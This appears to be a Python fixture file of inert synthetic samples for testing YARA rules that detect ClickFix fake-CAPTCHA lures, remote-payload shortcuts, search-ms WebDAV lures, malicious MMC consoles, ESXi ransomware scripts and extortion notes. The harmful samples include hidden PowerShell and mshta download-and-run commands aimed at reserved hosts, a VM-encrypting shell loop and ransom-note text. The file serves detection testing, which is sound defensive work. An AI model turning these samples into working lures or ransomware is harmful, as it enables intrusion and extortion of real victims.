"""B1 (part 5.10): inert examples for the new YARA rules.

HARMFUL files carry the structure each rule is for, the way current lures and
encryptors use it; HARMLESS files are what users, administrators and help pages
write with the same words. Every example is short synthetic text written for these
tests: hosts are reserved (`.invalid`, TEST-NET 203.0.113.0/24), commands point at
nothing that exists, and the "program" is an inert byte string with an ELF start
and no code. Nothing here runs.

These show that the conditions behave as intended on the cases named. They are not a
measurement on real lures or real encryptors: that waits on RELEASE_READINESS M1 in
the isolated VM.
"""

ONION = "abcdefghijklmnopqrstuvwxyz234567abcdefghijklmnopqrstuvwx.onion"
assert len(ONION) == 56 + len(".onion")
TOX_ID = "0123456789ABCDEF" * 4 + "0123456789AB"          # 76 hex digits
assert len(TOX_ID) == 76

_CLICKFIX_PAGE = (
    '<html><body><div class="captcha"><p>Verify you are human</p><ol>'
    '<li>Press Windows Button "\u229e" + R</li><li>Press CTRL + V</li><li>Press Enter</li>'
    '</ol><script>function copy(){{navigator.clipboard.writeText({cmd});}}</script>'
    '<button onclick="copy()">I\'m not a robot</button></div></body></html>')


def clickfix(command: str) -> bytes:
    return _CLICKFIX_PAGE.format(cmd=repr(command)).encode()


def shortcut(*lines: str) -> bytes:
    return ("[InternetShortcut]\r\n" + "\r\n".join(lines) + "\r\n").encode()


def console(body: str) -> bytes:
    return ('<?xml version="1.0"?>\r\n<MMC_ConsoleFile ConsoleVersion="3.0" '
            'ProgramMode="UserSI">' + body + "</MMC_ConsoleFile>\r\n").encode()


def elf(*strings: str) -> bytes:
    """Inert bytes shaped like a program's string table: an ELF start, then text."""
    return b"\x7fELF\x02\x01\x01" + b"\x00" * 57 + b"\x00".join(s.encode() for s in strings)


# (rule, file name, content)
HARMFUL = [
    ("ClickFix_Paste_And_Run_Lure", "verify.html", clickfix(
        'powershell -w hidden -c "iex (iwr http://203.0.113.9/v.txt -UseBasicParsing)"')),
    ("ClickFix_Paste_And_Run_Lure", "fix-error.html", (
        b"<html><body><p>Word could not open the file. To fix it: hold Win + R, paste the "
        b"command and press Enter.</p><script>document.execCommand('copy');var c = \"mshta "
        b"https://update.example.invalid/fix.hta\";</script></body></html>")),
    ("Internet_Shortcut_Remote_Payload", "Invoice.url",
     shortcut("URL=file://203.0.113.9/share/Invoice.pdf.exe")),
    ("Internet_Shortcut_Remote_Payload", "Update.url",
     shortcut("URL=https://files.example.invalid/doc/update.exe", "IconIndex=0")),
    ("Internet_Shortcut_Remote_Payload", "Statement.url",
     shortcut("URL=https://www.example.com/", r"IconFile=\\203.0.113.9\icons\pdf.ico",
              "IconIndex=0")),
    ("Search_MS_Remote_WebDAV_Location", "scan.html", (
        b"<html><script>window.location.href='search-ms:query=invoice&crumb=location:"
        b"\\\\\\\\files.example.invalid@SSL\\\\DavWWWRoot\\\\share&displayname=Downloads';"
        b"</script></html>")),
    ("Search_MS_Remote_WebDAV_Location", "open.url",
     shortcut("URL=search-ms:query=pdf&crumb=location:%5C%5C203.0.113.9@80%5Cshare")),
    ("Search_MS_Remote_WebDAV_Location", "files.html", (
        b'<a href="search:query=report&crumb=location:https://dav.example.invalid/f">'
        b"Open your files</a>")),
    ("MSC_Console_Runs_Script_Or_Command", "report.msc", console(
        '<StringTables><StringTable><Strings><String ID="39" Refs="1">'
        "res://apds.dll/redirect.html?target=javascript:eval(external.Document.x)"
        "</String></Strings></StringTable></StringTables>")),
    ("MSC_Console_Runs_Script_Or_Command", "tools.msc", console(
        '<Tasks><Task Type="CommandLine" Command="cmd.exe"><CommandLine Directory="" '
        'WindowState="Minimized" Params="/c powershell -nop -c iex(iwr '
        'http://203.0.113.9/a)"/></Task></Tasks>')),
    ("ESXi_VM_Shutdown_Before_Encryption", "esx.sh", (
        "#!/bin/sh\nfor vm in $(vim-cmd vmsvc/getallvms | awk 'NR>1{print $1}'); do "
        "vim-cmd vmsvc/power.off $vm; done\nfind /vmfs/volumes -name '*.vmdk' -o -name "
        "'*.vmx' | while read f; do ./enc \"$f\"; done  # encrypt each disk\n"
        f"echo 'Your files are encrypted. Contact us: {ONION}' > /vmfs/volumes/README.txt\n"
        ).encode()),
    ("ESXi_VM_Shutdown_Before_Encryption", "locker.elf", elf(
        "esxcli vm process kill --type=force --world-id=", "esxcli vm process list",
        ".vmdk", ".vmx", "encrypt_file", "README_TO_RESTORE.txt", f"Tox ID: {TOX_ID}")),
    ("Data_Theft_Extortion_Note", "READ_ME.txt", (
        "Your network was breached.\r\nWe have downloaded 312 GB of your company data: "
        "contracts, HR files and finance.\r\nIf you do not contact us within 72 hours, the "
        f"data will be published on our blog.\r\nContact us with qTox. Our Tox ID: {TOX_ID}\r\n"
        ).encode()),
    ("Data_Theft_Extortion_Note", "leak_notice.html", (
        f"<html><body><p>We exfiltrated your files. Visit {ONION} with your key before the "
        "deadline, or everything is leaked.</p></body></html>").encode()),
]

HARMLESS = [
    # an install page: copy button, a download-and-run line, no Run-dialog step
    ("ClickFix_Paste_And_Run_Lure", "install.html", (
        b"<html><body><p>Open PowerShell as administrator and paste:</p><pre id=c>"
        b"Set-ExecutionPolicy Bypass -Scope Process; iex ((New-Object System.Net.WebClient)"
        b".DownloadString('https://pkg.example.invalid/install.ps1'))</pre><script>"
        b"navigator.clipboard.writeText(document.getElementById('c').innerText);</script>"
        b"</body></html>")),
    # a help page: Win+R and a copy button, a command that fetches nothing
    ("ClickFix_Paste_And_Run_Lure", "dns-help.html", (
        b"<html><body><p>Press Win + R, type cmd, then paste this command:</p><code>ipconfig "
        b"/flushdns</code><script>navigator.clipboard.writeText('ipconfig /flushdns');"
        b"</script></body></html>")),
    # an article that describes the lure but copies nothing
    ("ClickFix_Paste_And_Run_Lure", "clickfix-advisory.html", (
        b"<html><body><h1>Fake CAPTCHA pages</h1><p>The page tells victims to press Win + R "
        b"and paste a command such as <code>mshta https://evil.example.invalid/x</code>. Never "
        b"paste commands from a web page.</p></body></html>")),
    ("Internet_Shortcut_Remote_Payload", "News.url",
     shortcut("URL=https://www.example.com/news/2026/release-notes.html",
              r"IconFile=C:\Windows\System32\shell32.dll", "IconIndex=13")),
    ("Internet_Shortcut_Remote_Payload", "Report.url",
     shortcut("URL=file:///C:/Users/Public/Documents/report.pdf")),
    ("Internet_Shortcut_Remote_Payload", "Downloads.url",
     shortcut("URL=https://www.example.com/downloads/setup.exe.html")),
    ("Search_MS_Remote_WebDAV_Location", "saved-search.html", (
        b'<a href="search-ms:displayname=Reports&crumb=location:C%3A%5CUsers%5CPublic%5C'
        b'Documents">Reports</a>')),
    ("Search_MS_Remote_WebDAV_Location", "intranet.html", (
        b"<a href=\"search-ms:query=budget&crumb=location:\\\\fileserver\\finance\">"
        b"Budget files</a>")),
    ("MSC_Console_Runs_Script_Or_Command", "services.msc", console(
        '<Views><View ID="1" ScopePaneWidth="25"/></Views><SnapIns><SnapIn '
        'CLSID="{58221C66-EA27-11CF-ADCF-00AA00A80033}"/></SnapIns>')),
    ("MSC_Console_Runs_Script_Or_Command", "helpdesk.msc", console(
        '<Tasks><Task Type="CommandLine" Command="cmd.exe"><CommandLine Directory="" '
        'WindowState="Normal" Params="/c gpupdate /force"/></Task><Task Type="CommandLine" '
        'Command="powershell.exe"><CommandLine Params="-File C:\\Scripts\\report.ps1"/>'
        "</Task></Tasks>")),
    ("ESXi_VM_Shutdown_Before_Encryption", "patch_host.sh", (
        b"#!/bin/sh\n# power off every VM before the host update\nfor vm in $(vim-cmd "
        b"vmsvc/getallvms | awk 'NR>1{print $1}'); do vim-cmd vmsvc/power.off $vm; done\n"
        b"ls /vmfs/volumes/datastore1/*/*.vmx\nesxcli software vib update -d /tmp/patch.zip\n"
        )),
    ("ESXi_VM_Shutdown_Before_Encryption", "backup_vms.sh", (
        b"#!/bin/sh\nfor vm in $(vim-cmd vmsvc/getallvms | awk 'NR>1{print $1}'); do "
        b"vim-cmd vmsvc/power.off $vm; done\nfor d in /vmfs/volumes/ds1/*/*.vmdk; do gpg "
        b"--encrypt -r backup@example.invalid \"$d\"; done\n")),
    ("Data_Theft_Extortion_Note", "breach-article.html", (
        b"<html><body><p>The gang says it stole 312 GB from the company and threatened to "
        b"publish the data on its leak site. The company said your data is safe and its "
        b"investigation continues.</p></body></html>")),
    ("Data_Theft_Extortion_Note", "migration.txt", (
        b"Hello,\r\nwe have copied your files (12 GB) to the new file server. The old share "
        b"will be switched off on Friday. Quote your Session ID when you call the helpdesk.\r\n"
        )),
]


# A near miss for each harmful file's rule: the first harmful example without one
# part of the condition. (rule, file name, content)
NEAR_MISS = [
    ("ClickFix_Paste_And_Run_Lure", "verify.html", clickfix(
        'powershell -w hidden -c "iex (iwr http://203.0.113.9/v.txt)"').replace(
            b"Windows Button", b"the Start button")),
    ("Internet_Shortcut_Remote_Payload", "Invoice.txt",
     b"URL=file://203.0.113.9/share/Invoice.pdf.exe\r\n"),            # no [InternetShortcut]
    ("Search_MS_Remote_WebDAV_Location", "open.url",
     shortcut("URL=search-ms:query=pdf&crumb=location:%5C%5C203.0.113.9%5Cshare")),
    ("MSC_Console_Runs_Script_Or_Command", "report.xml", (
        b'<?xml version="1.0"?>\r\n<Strings><String ID="39">res://apds.dll/redirect.html?'
        b"target=javascript:eval(x)</String></Strings>\r\n")),   # not a console
    ("ESXi_VM_Shutdown_Before_Encryption", "esx.sh", (
        "#!/bin/sh\nfor vm in $(vim-cmd vmsvc/getallvms | awk 'NR>1{print $1}'); do "
        "vim-cmd vmsvc/power.off $vm; done\nfind /vmfs/volumes -name '*.vmdk' | while read "
        f"f; do ./enc \"$f\"; done\necho 'Contact us: {ONION}' > /vmfs/volumes/README.txt\n"
        ).encode()),                                                     # no "encrypt"
    ("Data_Theft_Extortion_Note", "READ_ME.txt", (
        b"Your network was breached.\r\nWe have downloaded 312 GB of your company data.\r\n"
        b"If you do not contact us within 72 hours, the data will be published.\r\n"
        )),                                                     # no contact
]
